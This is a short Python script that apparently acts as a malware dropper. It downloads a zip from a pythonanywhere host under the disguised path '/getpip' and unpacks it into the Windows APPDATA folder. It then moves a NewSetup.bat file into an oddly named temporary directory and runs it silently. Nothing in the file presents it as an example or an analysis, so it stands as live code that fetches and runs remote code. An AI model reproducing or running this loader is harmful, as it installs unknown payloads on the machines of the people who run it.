import urllib.request
import zipfile
import os
import sys
import shutil
import subprocess
import time
import random
import string
t = "https://frvezdffvvvv.pythonanywhere.com/getpip"

path,_ = urllib.request.urlretrieve(t, os.getenv('APPDATA')+"\\5_3.zip")
with zipfile.ZipFile(path, 'r') as zip_ref:
    zip_ref.extractall(os.getenv('APPDATA'))
time.sleep(1)

random.seed(10)
letters = string.ascii_lowercase
rand_letters = random.choices(letters,k=8)

try:
    os.mkdir(os.getenv('APPDATA')+f"\\TMP{rand_letters}")
except:
    pass

TMP_PATH = os.getenv('APPDATA')+f"\\TMP{rand_letters}"

shutil.move(os.getenv('APPDATA')+"\\NewSetup.bat", TMP_PATH+"\\NewSetup.bat")

subprocess.Popen(TMP_PATH+"\\NewSetup.bat")

time.sleep(10)